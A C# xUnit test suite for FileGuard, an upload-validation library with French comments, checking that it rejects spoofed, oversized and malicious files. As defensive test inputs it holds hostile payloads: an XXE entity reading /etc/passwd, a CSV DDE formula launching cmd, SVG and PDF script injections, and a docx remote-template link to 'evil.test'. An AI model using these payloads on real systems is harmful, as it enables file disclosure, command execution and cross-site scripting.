using FileGuard.Abstractions;
using FileGuard.Extensions;
using FileGuard.Policies;
using FileGuard.Tests.Helpers;
using Microsoft.Extensions.DependencyInjection;
using static Xunit.Assert;
using Xunit;
using Microsoft.AspNetCore.Http;
using Microsoft.AspNetCore.Routing;
using Microsoft.AspNetCore.Builder;

namespace FileGuard.Tests;

[Collection("FilePolicyRegistry")]
public sealed class FileGuardValidationTests : IDisposable
{
    public FileGuardValidationTests()
    {
        FilePolicyRegistry.Reset();
    }

    public void Dispose()
    {
        FilePolicyRegistry.Reset();
    }

    // =========================================================================
    // 1. POLITIQUES (DEFAULT POLICY, NAMED POLICY, AUTONOMOUS POLICY)
    // =========================================================================

    [Fact]
    public async Task ValidateWithPolicyAsync_DefaultPolicy_ValidatesSuccessfully()
    {
        var services = new ServiceCollection();
        services.AddFileGuard(options =>
        {
            options.AddDefaultPolicy(policy => policy
                .AllowImages(ImageFormat.Png | ImageFormat.Webp)
                .MaxSize(FileSize.FromKilobytes(10)));
        });

        var file = TestFileFactory.CreateValidPng("avatar.png");
        var status = await file.ValidateWithPolicyAsync();

        Assert.Equal(FileValidationStatus.Valid, status);
    }

    [Fact]
    public void ValidateWithPolicy_WhenNoDefaultPolicyConfigured_ReturnsPolicyNotFound()
    {
        var file = TestFileFactory.CreateValidPng();
        var status = file.ValidateWithPolicy();

        Assert.Equal(FileValidationStatus.PolicyNotFound, status);
    }

    [Fact]
    public async Task ValidateWithPolicyAsync_NamedPolicy_EnforcesMaxSizeAndFormat()
    {
        var services = new ServiceCollection();
        services.AddFileGuard(options =>
        {
            options.AddPolicy("StrictAvatar", policy => policy
                .AllowImages(ImageFormat.Png)
                .MaxSize(20)); // 20 octets max
        });

        var tooLargeFile = TestFileFactory.CreateValidPng("avatar.png", extraPaddingBytes: 50);
        var status = await tooLargeFile.ValidateWithPolicyAsync("StrictAvatar");

        Assert.Equal(FileValidationStatus.FileTooLarge, status);
    }

    [Fact]
    public void ValidateWithPolicy_AutonomousPolicyInstance_WorksWithoutGlobalRegistration()
    {
        var policy = FileValidationPolicy.Create()
            .AllowImages(ImageFormat.Webp)
            .Build();

        var webpFile = TestFileFactory.CreateValidWebp("banner.webp");

        Assert.Equal(FileValidationStatus.Valid, webpFile.ValidateWithPolicy(policy));
    }

    // =========================================================================
    // 2. ANTI-SPOOFING & MAGIC BYTES
    // =========================================================================

    [Fact]
    public void IsPng_ExeRenamedAsPng_ReturnsFalse()
    {
        // Header MZ d'un exécutable Windows renommé en .png
        byte[] fakePng = [0x4D, 0x5A, 0x90, 0x00, 0x03, 0x00, 0x00, 0x00, 0x04, 0x00];
        var file = TestFileFactory.CreateFromBytes("malware.png", fakePng);

        Assert.False(file.IsPng());
    }

    [Fact]
    public void ValidateWithPolicy_JpgContentWithPngExtension_ReturnsInvalidSignature()
    {
        var policy = FileValidationPolicy.Create()
            .AllowImages(ImageFormat.Jpg | ImageFormat.Png)
            .Build();

        // Signature JPEG dans un fichier nommé .png (mode strict)
        byte[] jpegBytes = [0xFF, 0xD8, 0xFF, 0xE0, 0x00, 0x10];
        var mismatchedFile = TestFileFactory.CreateFromBytes("photo.png", jpegBytes);

        Assert.Equal(FileValidationStatus.InvalidSignature, mismatchedFile.ValidateWithPolicy(policy));
    }

    // =========================================================================
    // 3. CONTENEURS OFFICE (DOCX, XLSX) & PROTECTION ZIP BOMB
    // =========================================================================

    [Fact]
    public async Task IsXlsxAsync_ValidOpenXmlArchive_ReturnsTrue()
    {
        var xlsxFile = TestFileFactory.CreateZipArchive(
            "comptabilite.xlsx",
            ("[Content_Types].xml", "<Types></Types>"u8.ToArray()),
            ("xl/workbook.xml", "<workbook></workbook>"u8.ToArray()));

        Assert.True(await xlsxFile.IsXlsxAsync());
        Assert.False(await xlsxFile.IsDocxAsync());
    }

    [Fact]
    public void ValidateWithPolicy_StandardZipRenamedAsXlsx_ReturnsInvalidContentStructure()
    {
        var policy = FileValidationPolicy.Create()
            .AllowDocuments(DocumentFormat.Xlsx)
            .Build();

        var fakeXlsx = TestFileFactory.CreateZipArchive(
            "archive.xlsx",
            ("payload.jar", [0xCA, 0xFE, 0xBA, 0xBE]));

        Assert.Equal(FileValidationStatus.InvalidContentStructure, fakeXlsx.ValidateWithPolicy(policy));
    }

    [Fact]
    public void ValidateWithPolicy_ExcessiveArchiveEntries_ReturnsZipBomb()
    {
        var policy = FileValidationPolicy.Create()
            .AllowDocuments(DocumentFormat.Docx)
            .WithArchiveLimits(maxEntries: 3)
            .Build();

        var bombDocx = TestFileFactory.CreateZipArchive(
            "bomb.docx",
            ("[Content_Types].xml", "<Types/>"u8.ToArray()),
            ("word/document.xml", "<doc/>"u8.ToArray()),
            ("word/extra1.xml", "1"u8.ToArray()),
            ("word/extra2.xml", "2"u8.ToArray()));

        Assert.Equal(FileValidationStatus.ZipBomb, bombDocx.ValidateWithPolicy(policy));
    }

    [Fact]
    public void ValidateWithPolicy_HighCompressionRatio_ReturnsZipBomb()
    {
        var policy = FileValidationPolicy.Create()
            .AllowDocuments(DocumentFormat.Xlsx)
            .Build();

        // 2 Mio de zéros qui se compressent à quelques octets (ratio > 100:1)
        byte[] hugeZeros = new byte[2 * 1_048_576];
        var bombXlsx = TestFileFactory.CreateZipArchive(
            "ratio_bomb.xlsx",
            ("[Content_Types].xml", "<Types/>"u8.ToArray()),
            ("xl/sharedStrings.xml", hugeZeros));

        Assert.Equal(FileValidationStatus.ZipBomb, bombXlsx.ValidateWithPolicy(policy));
    }

    // =========================================================================
    // 4. SÉCURITÉ SVG (ANTI-JS / XSS) & XML (ANTI-XXE)
    // =========================================================================

    [Fact]
    public void IsSvg_CleanVectorGraphic_ReturnsTrue()
    {
        string cleanSvg = """
            <?xml version="1.0" encoding="UTF-8"?>
            <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 100 100">
              <circle cx="50" cy="50" r="40" fill="blue" />
            </svg>
            """;

        var file = TestFileFactory.CreateFromText("logo.svg", cleanSvg, includeUtf8Bom: true);
        Assert.True(file.IsSvg());
    }

    [Fact]
    public void ValidateWithPolicy_SvgWithEmbeddedScript_ReturnsDangerousContentDetected()
    {
        var policy = FileValidationPolicy.Create()
            .AllowImages(ImageFormat.Svg)
            .Build();

        string maliciousSvg = """
            <svg xmlns="http://www.w3.org/2000/svg">
              <circle cx="50" cy="50" r="40" />
              <script>alert('XSS')</script>
            </svg>
            """;

        var file = TestFileFactory.CreateFromText("xss.svg", maliciousSvg);
        Assert.Equal(FileValidationStatus.DangerousContentDetected, file.ValidateWithPolicy(policy));
    }

    [Fact]
    public void ValidateWithPolicy_XmlWithDoctypeEntity_ReturnsExternalEntityDetected()
    {
        var policy = FileValidationPolicy.Create()
            .AllowDocuments(DocumentFormat.Xml)
            .Build();

        string xxeXml = """
            <?xml version="1.0"?>
            <!DOCTYPE foo [
              <!ENTITY xxe SYSTEM "file:///etc/passwd">
            ]>
            <root>&xxe;</root>
            """;

        var file = TestFileFactory.CreateFromText("exploit.xml", xxeXml);
        Assert.Equal(FileValidationStatus.ExternalEntityDetected, file.ValidateWithPolicy(policy));
    }

    // =========================================================================
    // 5. INTÉGRITÉ DU FLUX (STREAM POSITION)
    // =========================================================================

    [Fact]
    public async Task ValidateWithPolicyAsync_AlwaysRestoresStreamPosition()
    {
        var file = TestFileFactory.CreateValidPng("test.png", extraPaddingBytes: 100);
        await using var stream = file.OpenReadStream();
        stream.Position = 12;

        var policy = FileValidationPolicy.Create()
            .AllowImages(ImageFormat.Png)
            .Build();

        var status = await file.ValidateWithPolicyAsync(policy);

        Assert.Equal(FileValidationStatus.Valid, status);
        Assert.Equal(12, stream.Position);
    }

    // =========================================================================
    // 6. FORMATS AUDIO (MP3, WAV, OGG, FLAC, M4A & ANTI-SPOOFING)
    // =========================================================================

    [Fact]
    public async Task IsAudioAsync_AllSupportedFormats_ReturnTrue()
    {
        var mp3Id3 = TestFileFactory.CreateValidMp3WithId3();
        var mp3Raw = TestFileFactory.CreateValidMp3RawFrame();
        var wav = TestFileFactory.CreateValidWav();
        var ogg = TestFileFactory.CreateValidOgg();
        var flac = TestFileFactory.CreateValidFlac();
        var m4a = TestFileFactory.CreateValidM4a();

        Assert.True(await mp3Id3.IsAudioAsync());
        Assert.True(await mp3Raw.IsAudioAsync());
        Assert.True(await wav.IsAudioAsync());
        Assert.True(await ogg.IsAudioAsync());
        Assert.True(await flac.IsAudioAsync());
        Assert.True(await m4a.IsAudioAsync());
    }

    [Fact]
    public void DirectAudioMethods_MatchOnlyTargetFormat()
    {
        var wavFile = TestFileFactory.CreateValidWav("effect.wav");
        var flacFile = TestFileFactory.CreateValidFlac("master.flac");
        var m4aFile = TestFileFactory.CreateValidM4a("note.m4a");

        Assert.True(wavFile.IsWav());
        Assert.False(wavFile.IsMp3());

        Assert.True(flacFile.IsFlac());
        Assert.True(m4aFile.IsM4a());
    }

    [Fact]
    public void IsAudio_WithSpecificFlags_RejectsExcludedAudioFormat()
    {
        var oggFile = TestFileFactory.CreateValidOgg("audio.ogg");

        // Seuls MP3 et WAV sont autorisés
        bool isAllowed = oggFile.IsAudio(AudioFormat.Mp3 | AudioFormat.Wav);

        Assert.False(isAllowed);
    }

    [Fact]
    public async Task ValidateWithPolicyAsync_AudioPolicy_ValidatesAndEnforcesStrictExtension()
    {
        var policy = FileValidationPolicy.Create()
            .AllowAudios(AudioFormat.Mp3 | AudioFormat.M4a)
            .MaxSize(FileSize.FromMegabytes(10))
            .Build();

        var validM4a = TestFileFactory.CreateValidM4a("interview.m4a");
        Assert.Equal(FileValidationStatus.Valid, await validM4a.ValidateWithPolicyAsync(policy));

        // Signature WAV déguisée en .mp3 -> rejetée en mode strict
        var wavBytes = new byte[] { 0x52, 0x49, 0x46, 0x46, 0x24, 0x00, 0x00, 0x00, 0x57, 0x41, 0x56, 0x45 };
        var spoofedMp3 = TestFileFactory.CreateFromBytes("fake.mp3", wavBytes);

        Assert.Equal(FileValidationStatus.InvalidSignature, await spoofedMp3.ValidateWithPolicyAsync(policy));
    }

    [Fact]
    public void IsMp3_WebpRiffHeaderRenamedAsWav_ReturnsFalse()
    {
        // Vérifie que le masque RIFF....WAVE ne confond pas un RIFF....WEBP renommé en .wav
        byte[] webpBytes = [0x52, 0x49, 0x46, 0x46, 0x24, 0x00, 0x00, 0x00, 0x57, 0x45, 0x42, 0x50];
        var webpAsWav = TestFileFactory.CreateFromBytes("not_audio.wav", webpBytes);

        Assert.False(webpAsWav.IsWav());
    }

        [Fact]
    public void IsJpg_ValidHeaderWithoutEoiTrailer_ReturnsFalse()
    {
        // Header JPEG valide mais tronqué / polyglotte sans marqueur FF D9 en fin de fichier
        byte[] truncatedJpg = [0xFF, 0xD8, 0xFF, 0xE0, 0x00, 0x10, 0x4A, 0x46, 0x49, 0x46];
        var file = TestFileFactory.CreateFromBytes("broken.jpg", truncatedJpg);

        Assert.False(file.IsJpg());
    }

    [Fact]
    public void ValidateWithPolicy_PdfWithEmbeddedJavaScript_ReturnsDangerousContentDetected()
    {
        var policy = FileValidationPolicy.Create()
            .AllowDocuments(DocumentFormat.Pdf)
            .Build();

        string maliciousPdf = """
            %PDF-1.7
            1 0 obj << /Type /Catalog /OpenAction 2 0 R >> endobj
            2 0 obj << /S /JavaScript /JS (app.alert('XSS')) >> endobj
            %%EOF
            """;

        var file = TestFileFactory.CreateFromText("facture.pdf", maliciousPdf);
        Assert.Equal(FileValidationStatus.DangerousContentDetected, file.ValidateWithPolicy(policy));
    }

    [Fact]
    public void ValidateWithPolicy_CsvWithFormulaInjection_ReturnsFormulaInjectionDetected()
    {
        var policy = FileValidationPolicy.Create()
            .AllowDocuments(DocumentFormat.Csv)
            .Build();

        string maliciousCsv = "Nom;Prenom;Montant\nDupont;Jean;=cmd|' /C calc'!A0";
        var file = TestFileFactory.CreateFromText("import.csv", maliciousCsv);

        Assert.Equal(FileValidationStatus.FormulaInjectionDetected, file.ValidateWithPolicy(policy));
    }

        private sealed class NonSeekableStream(Stream inner) : Stream
    {
        public override bool CanRead => inner.CanRead;
        public override bool CanSeek => false;
        public override bool CanWrite => false;
        public override long Length => throw new NotSupportedException();
        public override long Position { get => throw new NotSupportedException(); set => throw new NotSupportedException(); }
        public override void Flush() => inner.Flush();
        public override int Read(byte[] buffer, int offset, int count) => inner.Read(buffer, offset, count);
        public override long Seek(long offset, SeekOrigin origin) => throw new NotSupportedException();
        public override void SetLength(long value) => throw new NotSupportedException();
        public override void Write(byte[] buffer, int offset, int count) => throw new NotSupportedException();
    }

    [Fact]
    public async Task ValidateWithPolicyAsync_NonSeekableStream_ReplaysAllBytesWithoutLoss()
    {
        byte[] pngHeader = [0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A];
        byte[] body = new byte[200];
        Random.Shared.NextBytes(body);
        byte[] fullPayload = [.. pngHeader, .. body];

        await using var rawNonSeekable = new NonSeekableStream(new MemoryStream(fullPayload));
        var policy = FileValidationPolicy.Create().AllowImages(ImageFormat.Png).Build();

        var result = await rawNonSeekable.ValidateWithPolicyAsync("stream.png", policy);

        Assert.True(result.IsValid);
        Assert.False(result.Stream.CanSeek);

        await using var output = new MemoryStream();
        await result.Stream.CopyToAsync(output);

        Assert.Equal(fullPayload, output.ToArray());
    }

        // =========================================================================
    // 7. FORMATS PERSONNALISÉS (AllowCustomFormat)
    // =========================================================================

    [Fact]
    public async Task ValidateWithPolicyAsync_CustomFormat_ValidatesHeaderAndOffset()
    {
        // Exemple : fichier SQLite 3 commençant par "SQLite format 3\0"
        byte[] sqliteMagic = "SQLite format 3\0"u8.ToArray();

        var policy = FileValidationPolicy.Create()
            .AllowCustomFormat("sqlite", sqliteMagic)
            .MaxSize(FileSize.FromMegabytes(5))
            .Build();

        byte[] validPayload = [.. sqliteMagic, 0x10, 0x00, 0x01, 0x01];
        var validSqlite = TestFileFactory.CreateFromBytes("database.sqlite", validPayload);

        byte[] invalidPayload = "Not a sqlite file"u8.ToArray();
        var invalidSqlite = TestFileFactory.CreateFromBytes("database.sqlite", invalidPayload);

        Assert.Equal(FileValidationStatus.Valid, await validSqlite.ValidateWithPolicyAsync(policy));
        Assert.Equal(FileValidationStatus.InvalidSignature, await invalidSqlite.ValidateWithPolicyAsync(policy));
    }

    [Fact]
    public void ValidateWithPolicy_CustomFormatWithOffsetAndMask_MatchesCorrectly()
    {
        // Signature personnalisée à l'offset 4 avec 2 octets variables masqués : "CUST" + XX + "OK"
        byte[] pattern = [0x43, 0x55, 0x53, 0x54, 0x00, 0x00, 0x4F, 0x4B];
        byte[] mask    = [0xFF, 0xFF, 0xFF, 0xFF, 0x00, 0x00, 0xFF, 0xFF];

        var policy = FileValidationPolicy.Create()
            .AllowCustomFormat("cust", pattern, offset: 4, mask: mask)
            .Build();

        byte[] validFileBytes = [0x01, 0x02, 0x03, 0x04, 0x43, 0x55, 0x53, 0x54, 0x99, 0x88, 0x4F, 0x4B];
        var validFile = TestFileFactory.CreateFromBytes("export.cust", validFileBytes);

        Assert.Equal(FileValidationStatus.Valid, validFile.ValidateWithPolicy(policy));
    }

    // =========================================================================
    // 8. VALIDATION PAR LOT (IEnumerable<IFormFile> / IFormFileCollection)
    // =========================================================================

    [Fact]
    public async Task ValidateAllWithPolicyAsync_AllFilesValid_ReturnsValidBatchResult()
    {
        var policy = FileValidationPolicy.Create()
            .AllowImages(ImageFormat.Png | ImageFormat.Webp)
            .MaxSize(FileSize.FromKilobytes(50))
            .Build();

        var files = new FormFileCollection
        {
            TestFileFactory.CreateValidPng("photo1.png"),
            TestFileFactory.CreateValidWebp("photo2.webp")
        };

        var result = await files.ValidateAllWithPolicyAsync(policy);

        Assert.True(result.IsValid);
        Assert.Equal(FileValidationStatus.Valid, result.Status);
        Assert.Equal(-1, result.FailedFileIndex);
        Assert.Null(result.FailedFileName);
    }

    [Fact]
    public async Task ValidateAllWithPolicyAsync_SecondFileMalicious_FailsFastWithIndexAndName()
    {
        var policy = FileValidationPolicy.Create()
            .AllowImages(ImageFormat.Png | ImageFormat.Svg)
            .Build();

        var validPng = TestFileFactory.CreateValidPng("ok.png");
        var xssSvg = TestFileFactory.CreateFromText("piège.svg", "<svg><script>alert(1)</script></svg>");
        var thirdFile = TestFileFactory.CreateValidPng("jamais_atteint.png");

        var files = new FormFileCollection { validPng, xssSvg, thirdFile };

        var result = await files.ValidateAllWithPolicyAsync(policy);

        Assert.False(result.IsValid);
        Assert.Equal(FileValidationStatus.DangerousContentDetected, result.Status);
        Assert.Equal(1, result.FailedFileIndex);
        Assert.Equal("piège.svg", result.FailedFileName);
    }

        // =========================================================================
    // 9. ENDPOINT FILTER MINIMAL API (.AddFileGuard)
    // =========================================================================

    [Fact]
    public async Task MinimalApiEndpointFilter_ValidFile_ExecutesEndpointHandler()
    {
        await using var app = WebApplication.CreateBuilder().Build();
        FilePolicyRegistry.Initialize(new Dictionary<string, FileValidationPolicy>
        {
            ["Avatar"] = FileValidationPolicy.Create()
                .AllowImages(ImageFormat.Png)
                .MaxSize(FileSize.FromKilobytes(10))
                .Build()
        });

        bool handlerExecuted = false;
        app.MapPost("/upload", () =>
        {
            handlerExecuted = true;
            return Results.Ok("Uploaded");
        }).AddFileGuard("Avatar");

        var endpoint = ((IEndpointRouteBuilder)app).DataSources
            .SelectMany(ds => ds.Endpoints)
            .OfType<RouteEndpoint>()
            .Single();

        var httpContext = new DefaultHttpContext
        {
            RequestServices = app.Services
        };
        var formFiles = new FormFileCollection { TestFileFactory.CreateValidPng("avatar.png") };
        httpContext.Request.Form = new FormCollection([], formFiles);

        await endpoint.RequestDelegate!(httpContext);

        Assert.True(handlerExecuted);
        Assert.Equal(StatusCodes.Status200OK, httpContext.Response.StatusCode);
    }

    [Fact]
    public async Task MinimalApiEndpointFilter_FileTooLarge_BlocksHandlerAndReturns413()
    {
        await using var app = WebApplication.CreateBuilder().Build();
        FilePolicyRegistry.Initialize(new Dictionary<string, FileValidationPolicy>
        {
            ["TinyAvatar"] = FileValidationPolicy.Create()
                .AllowImages(ImageFormat.Png)
                .MaxSize(10) // 10 octets max
                .Build()
        });

        bool handlerExecuted = false;
        app.MapPost("/upload-tiny", () =>
        {
            handlerExecuted = true;
            return Results.Ok();
        }).AddFileGuard("TinyAvatar");

        var endpoint = ((IEndpointRouteBuilder)app).DataSources
            .SelectMany(ds => ds.Endpoints)
            .OfType<RouteEndpoint>()
            .Single();

        var httpContext = new DefaultHttpContext
        {
            RequestServices = app.Services
        };
        var formFiles = new FormFileCollection { TestFileFactory.CreateValidPng("large.png", extraPaddingBytes: 50) };
        httpContext.Request.Form = new FormCollection([], formFiles);

        await endpoint.RequestDelegate!(httpContext);

        Assert.False(handlerExecuted);
        Assert.Equal(StatusCodes.Status413PayloadTooLarge, httpContext.Response.StatusCode);
    }

    [Fact]
    public async Task MinimalApiEndpointFilter_MaliciousFile_BlocksHandlerAndReturns400()
    {
        await using var app = WebApplication.CreateBuilder().Build();
        FilePolicyRegistry.Initialize(new Dictionary<string, FileValidationPolicy>
        {
            ["XmlImport"] = FileValidationPolicy.Create()
                .AllowDocuments(DocumentFormat.Xml)
                .Build()
        });

        bool handlerExecuted = false;
        app.MapPost("/upload-xml", () =>
        {
            handlerExecuted = true;
            return Results.Ok();
        }).AddFileGuard("XmlImport");

        var endpoint = ((IEndpointRouteBuilder)app).DataSources
            .SelectMany(ds => ds.Endpoints)
            .OfType<RouteEndpoint>()
            .Single();

        var httpContext = new DefaultHttpContext
        {
            RequestServices = app.Services
        };
        var xxeFile = TestFileFactory.CreateFromText("xxe.xml", "<!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]><root/>");
        var formFiles = new FormFileCollection { xxeFile };
        httpContext.Request.Form = new FormCollection([], formFiles);

        await endpoint.RequestDelegate!(httpContext);

        Assert.False(handlerExecuted);
        Assert.Equal(StatusCodes.Status400BadRequest, httpContext.Response.StatusCode);
    }

    // =========================================================================
    // 10. PROTECTIONS RENFORCÉES (PDF HEX/FLATE, OFFICE MACROS/RELS, SVG, JSON)
    // =========================================================================

    [Fact]
    public void ValidateWithPolicy_PdfWithHexEscapedJs_ReturnsDangerousContentDetected()
    {
        var policy = FileValidationPolicy.Create()
            .AllowDocuments(DocumentFormat.Pdf)
            .Build();

        var pdf = TestFileFactory.CreateFromText("hex.pdf", "%PDF-1.7\n1 0 obj << /J#53 (app.alert(1)) >> endobj\n%%EOF");
        Assert.Equal(FileValidationStatus.DangerousContentDetected, pdf.ValidateWithPolicy(policy));
    }

    [Fact]
    public void ValidateWithPolicy_PdfWithFlateCompressedJs_ReturnsDangerousContentDetected()
    {
        var policy = FileValidationPolicy.Create()
            .AllowDocuments(DocumentFormat.Pdf)
            .Build();

        using var compressed = new MemoryStream();
        using (var zlib = new System.IO.Compression.ZLibStream(compressed, System.IO.Compression.CompressionLevel.Fastest, leaveOpen: true))
        {
            zlib.Write("1 0 obj << /OpenAction << /S /JavaScript /JS (alert(1)) >> >> endobj"u8);
        }

        byte[] header = "%PDF-1.7\n1 0 obj << /Filter /FlateDecode >>\nstream\n"u8.ToArray();
        byte[] footer = "\nendstream\nendobj\n%%EOF"u8.ToArray();
        byte[] fullPdf = [.. header, .. compressed.ToArray(), .. footer];

        var pdf = TestFileFactory.CreateFromBytes("compressed.pdf", fullPdf);
        Assert.Equal(FileValidationStatus.DangerousContentDetected, pdf.ValidateWithPolicy(policy));
    }

    [Fact]
    public void ValidateWithPolicy_DocxWithVbaMacro_ReturnsDangerousContentDetected()
    {
        var policy = FileValidationPolicy.Create()
            .AllowDocuments(DocumentFormat.Docx)
            .Build();

        var docx = TestFileFactory.CreateZipArchive("macro.docx",
            ("[Content_Types].xml", "<Types/>"u8.ToArray()),
            ("word/document.xml", "<w:document/>"u8.ToArray()),
            ("word/vbaProject.bin", "MZ_FAKE_VBA"u8.ToArray()));

        Assert.Equal(FileValidationStatus.DangerousContentDetected, docx.ValidateWithPolicy(policy));
    }

    [Fact]
    public void ValidateWithPolicy_DocxWithExternalTemplateRelationship_ReturnsDangerousContentDetected()
    {
        var policy = FileValidationPolicy.Create()
            .AllowDocuments(DocumentFormat.Docx)
            .Build();

        var docx = TestFileFactory.CreateZipArchive("template_injection.docx",
            ("[Content_Types].xml", "<Types/>"u8.ToArray()),
            ("word/document.xml", "<w:document/>"u8.ToArray()),
            ("word/_rels/settings.xml.rels", "<Relationships><Relationship Id=\"rId1\" Type=\"http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate\" Target=\"https://evil.test/payload.dotm\" TargetMode=\"External\"/></Relationships>"u8.ToArray()));

        Assert.Equal(FileValidationStatus.DangerousContentDetected, docx.ValidateWithPolicy(policy));
    }

    [Fact]
    public void ValidateWithPolicy_DocxWithBenignExternalHyperlink_ReturnsValid()
    {
        var policy = FileValidationPolicy.Create()
            .AllowDocuments(DocumentFormat.Docx)
            .Build();

        var docx = TestFileFactory.CreateZipArchive("hyperlink.docx",
            ("[Content_Types].xml", "<Types/>"u8.ToArray()),
            ("word/document.xml", "<w:document/>"u8.ToArray()),
            ("word/_rels/document.xml.rels", "<Relationships><Relationship Id=\"rId1\" Type=\"http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink\" Target=\"https://example.com\" TargetMode=\"External\"/></Relationships>"u8.ToArray()));

        Assert.Equal(FileValidationStatus.Valid, docx.ValidateWithPolicy(policy));
    }

    [Fact]
    public void ValidateWithPolicy_SvgWithEncodedEntityAndDomEvent_ReturnsDangerousContentDetected()
    {
        var policy = FileValidationPolicy.Create()
            .AllowImages(ImageFormat.Svg)
            .Build();

        var svgEncoded = TestFileFactory.CreateFromText("encoded.svg", "<svg xmlns=\"http://www.w3.org/2000/svg\"><a href=\"java&#x73;cript:alert(1)\">x</a></svg>");
        var svgEvent = TestFileFactory.CreateFromText("event.svg", "<svg xmlns=\"http://www.w3.org/2000/svg\"><rect onanimationstart=\"alert(1)\"/></svg>");

        Assert.Equal(FileValidationStatus.DangerousContentDetected, svgEncoded.ValidateWithPolicy(policy));
        Assert.Equal(FileValidationStatus.DangerousContentDetected, svgEvent.ValidateWithPolicy(policy));
    }

    [Fact]
    public void ValidateWithPolicy_MalformedJson_ReturnsInvalidContentStructure()
    {
        var policy = FileValidationPolicy.Create()
            .AllowDocuments(DocumentFormat.Json)
            .Build();

        var badJson = TestFileFactory.CreateFromText("bad.json", "{ \"key\": invalid }");
        Assert.Equal(FileValidationStatus.InvalidContentStructure, badJson.ValidateWithPolicy(policy));
    }
}
